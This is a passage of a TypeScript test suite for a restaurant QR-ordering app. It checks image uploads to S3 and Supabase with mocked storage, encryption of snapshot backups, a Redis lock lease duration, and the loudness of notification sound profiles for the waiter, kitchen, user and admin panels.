      checkAndSetCooldown: backing.checkAndSetCooldown.bind(backing),
      incrementRateLimit: backing.incrementRateLimit.bind(backing),
      saveTokenFamily: backing.saveTokenFamily.bind(backing),
      rotateToken: backing.rotateToken.bind(backing),
      revokeTokenFamily: backing.revokeTokenFamily.bind(backing),
      saveResetToken: backing.saveResetToken.bind(backing),
      consumeResetToken: backing.consumeResetToken.bind(backing),
      withLock: async (key, ttlMs, fn) => {
        lockLeases.push({ key, ttlMs });
        return backing.withLock(key, ttlMs, fn);
      },
      seedFeedbackOrders: backing.seedFeedbackOrders.bind(backing),
      hasFeedback: backing.hasFeedback.bind(backing),
      markFeedback: backing.markFeedback.bind(backing),
      setIntentIndex: backing.setIntentIndex.bind(backing),
      getIntentIndex: backing.getIntentIndex.bind(backing),
      setTelegramCallback: backing.setTelegramCallback.bind(backing),
      getTelegramCallback: backing.getTelegramCallback.bind(backing),
      pushDlqJob: backing.pushDlqJob.bind(backing),
      listDlqJobs: backing.listDlqJobs.bind(backing),
      listAllDlqEntries: backing.listAllDlqEntries.bind(backing),
      replaceDlqJobs: backing.replaceDlqJobs.bind(backing),
      publishEvent: backing.publishEvent.bind(backing),
      subscribeEvents: backing.subscribeEvents.bind(backing),
      ping: backing.ping.bind(backing),
    };
    g.__qrDineStore = redisSim;

    try {
      const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
      const upOk = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "thali.png",
      });
      expect(upOk.ok).toBe(true);
      if (upOk.ok) {
        expect(upOk.storage).toBe("s3");
        expect(upOk.url.startsWith("https://abcproj.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/")).toBe(true);
      }

      failNextPut = true;
      const upFail = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "thali.png",
      });
      expect(upFail.ok).toBe(false);
      if (!upFail.ok) {
        expect(upFail.status).toBe(503);
        expect(upFail.code).toBe("STORAGE_UPLOAD_FAILED");
      }

      // S3 snapshot must be encrypted at rest so PIN hashes / secrets never leak in public buckets
      failNextPut = false;
      const cfg = createDemoConfig();
      const snapToSave = {
        config: cfg,
        tables: [],
        menu: [],
        coupons: [],
        warnings: [],
        loadedAt: new Date().toISOString(),
      };
      await saveSnapshotReplica("sec-snap", snapToSave);
      const rawS3Snapshot = s3Objects.get("qr-dine-assets/snapshots/sec-snap.json") ?? "";
      expect(rawS3Snapshot.startsWith("enc:v1:")).toBe(true);
      expect(rawS3Snapshot.includes(cfg.qrSecret)).toBe(false);

      // Clear Redis snap key to force S3 snapshot read + decrypt
      await redisSim.del("snap:sec-snap");
      const loaded = await loadSnapshotReplica("sec-snap");
      expect(loaded?.config.qrSecret).toBe(cfg.qrSecret);
      expect(loaded?.fromFallbackSnapshot).toBe(true);

      // saveVenueTabUpdate must request a >= 45s Redis lock lease for multi-retry Sheets calls
      await redisSim.setJson("venue:snap:lease-test", snapToSave, 300);
      await saveVenueTabUpdate(
        {
          slug: "lease-test",
          restaurantName: "Lease Test",
          sheetId: "demo-saffron-courtyard",
          plan: "starter",
          status: "active",
          saPoolKey: "sa_01",
          ownerEmail: "o@example.com",
          ownerPhone: "",
          createdAt: new Date().toISOString(),
          notes: "",
        },
        { config: { ...cfg, restaurantName: "Updated Lease" } },
      );
      expect(lockLeases.find((l) => l.key === "venue:lease-test")?.ttlMs).toBeGreaterThanOrEqual(45_000);
    } finally {
      sendSpy.mockRestore();
      g.__qrDineStore = origStore;
      if (prevS3.endpoint !== undefined) process.env.S3_ENDPOINT = prevS3.endpoint;
      else delete process.env.S3_ENDPOINT;
      if (prevS3.bucket !== undefined) process.env.S3_BUCKET = prevS3.bucket;
      else delete process.env.S3_BUCKET;
      if (prevS3.key !== undefined) process.env.S3_ACCESS_KEY_ID = prevS3.key;
      else delete process.env.S3_ACCESS_KEY_ID;
      if (prevS3.secret !== undefined) process.env.S3_SECRET_ACCESS_KEY = prevS3.secret;
      else delete process.env.S3_SECRET_ACCESS_KEY;
      if (prevS3.cdn !== undefined) process.env.PUBLIC_CDN_BASE_URL = prevS3.cdn;
      else delete process.env.PUBLIC_CDN_BASE_URL;
    }
  });

  it("uploads images via native Supabase Storage REST API and encrypts private snapshot backups", async () => {
    const prevSupa = {
      url: process.env.SUPABASE_URL,
      key: process.env.SUPABASE_SECRET_KEY,
      s3Bucket: process.env.S3_BUCKET,
      s3Key: process.env.S3_ACCESS_KEY_ID,
      s3Sec: process.env.S3_SECRET_ACCESS_KEY,
      cdn: process.env.PUBLIC_CDN_BASE_URL,
    };
    delete process.env.S3_ACCESS_KEY_ID;
    delete process.env.S3_SECRET_ACCESS_KEY;
    delete process.env.PUBLIC_CDN_BASE_URL;
    process.env.SUPABASE_URL = "https://nlqrvxcsmptqpuqmbnlm.supabase.co";
    process.env.SUPABASE_SECRET_KEY = "sb_secret_test_123";

    const supaStore = new Map<string, string>();
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const urlStr = String(input);
      if (init?.method === "POST" && urlStr.includes("/storage/v1/object/")) {
        const pathKey = urlStr.split("/storage/v1/object/")[1]!;
        const bodyVal = typeof init.body === "string" ? init.body : Buffer.from(init.body as Uint8Array).toString("base64");
        supaStore.set(pathKey, bodyVal);
        return new Response(JSON.stringify({ Key: pathKey }), { status: 200 });
      }
      if (urlStr.includes("/storage/v1/object/authenticated/")) {
        const pathKey = urlStr.split("/storage/v1/object/authenticated/")[1]!;
        const hit = supaStore.get(pathKey);
        if (!hit) return new Response("Not found", { status: 404 });
        return new Response(hit, { status: 200 });
      }
      return origFetch(input, init);
    }) as typeof fetch;

    const g = globalThis as unknown as { __qrDineStore?: StoreAdapter };
    const origStore = g.__qrDineStore;
    const backing = new MemoryStore();
    g.__qrDineStore = Object.assign(Object.create(Object.getPrototypeOf(backing)), backing, {
      mode: "redis" as const,
    });

    try {
      expect(isCloudStorageConfigured()).toBe(true);
      const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
      const res = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "paneer.png",
      });
      expect(res.ok).toBe(true);
      if (res.ok) {
        expect(res.storage).toBe("supabase");
        expect(
          res.url.startsWith(
            "https://nlqrvxcsmptqpuqmbnlm.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/",
          ),
        ).toBe(true);
      }

      const cfg = createDemoConfig();
      const snap = {
        config: cfg,
        tables: [],
        menu: [],
        coupons: [],
        warnings: [],
        loadedAt: new Date().toISOString(),
      };
      await saveSnapshotReplica("supa-snap", snap);
      const rawStored = supaStore.get("qr-dine-snapshots/snapshots/supa-snap.json") ?? "";
      expect(rawStored.startsWith("enc:v1:")).toBe(true);

      await backing.del("snap:supa-snap");
      const restored = await loadSnapshotReplica("supa-snap");
      expect(restored?.config.qrSecret).toBe(cfg.qrSecret);
    } finally {
      globalThis.fetch = origFetch;
      g.__qrDineStore = origStore;
      if (prevSupa.url !== undefined) process.env.SUPABASE_URL = prevSupa.url;
      else delete process.env.SUPABASE_URL;
      if (prevSupa.key !== undefined) process.env.SUPABASE_SECRET_KEY = prevSupa.key;
      else delete process.env.SUPABASE_SECRET_KEY;
      if (prevSupa.s3Bucket !== undefined) process.env.S3_BUCKET = prevSupa.s3Bucket;
      else delete process.env.S3_BUCKET;
      if (prevSupa.s3Key !== undefined) process.env.S3_ACCESS_KEY_ID = prevSupa.s3Key;
      else delete process.env.S3_ACCESS_KEY_ID;
      if (prevSupa.s3Sec !== undefined) process.env.S3_SECRET_ACCESS_KEY = prevSupa.s3Sec;
      else delete process.env.S3_SECRET_ACCESS_KEY;
      if (prevSupa.cdn !== undefined) process.env.PUBLIC_CDN_BASE_URL = prevSupa.cdn;
      else delete process.env.PUBLIC_CDN_BASE_URL;
    }
  });

  it("defines distinct loud notification sound profiles for Waiter, Kitchen, User, and Admin panels", () => {
    const panelAlerts = [
      "waiter_call",
      "waiter_ready",
      "waiter_order",
      "kitchen_ticket",
      "kitchen_bump",
      "user_order_placed",
      "user_preparing",
      "user_ready",
      "user_paid",
      "user_call",
      "user_alert",
      "admin_order",
      "admin_alert",
      "action_ok",
    ] as const;

    for (const kind of panelAlerts) {
      const notes = SOUND_PROFILES[kind];
      expect(Array.isArray(notes)).toBe(true);
      expect(notes.length).toBeGreaterThanOrEqual(1);
      for (const n of notes) {
        expect(n.freq).toBeGreaterThan(200);
        expect(n.duration).toBeGreaterThan(0.1);
        expect(n.peak).toBeGreaterThanOrEqual(0.3);
      }
    }

    // Main attention chimes across Waiter, Kitchen, and User Ready peak loudly (>= 0.6)
    expect(Math.max(...SOUND_PROFILES.waiter_call.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);
    expect(Math.max(...SOUND_PROFILES.waiter_ready.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);
    expect(Math.max(...SOUND_PROFILES.kitchen_ticket.map((n) => n.peak))).toBeGreaterThanOrEqual(0.7);
    expect(Math.max(...SOUND_PROFILES.user_ready.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);

    // Safe no-op in Node SSR environment
    expect(unlockShiftAudio()).toBe(false);
    expect(playBellChime("waiter_call")).toBe(false);
  });
});
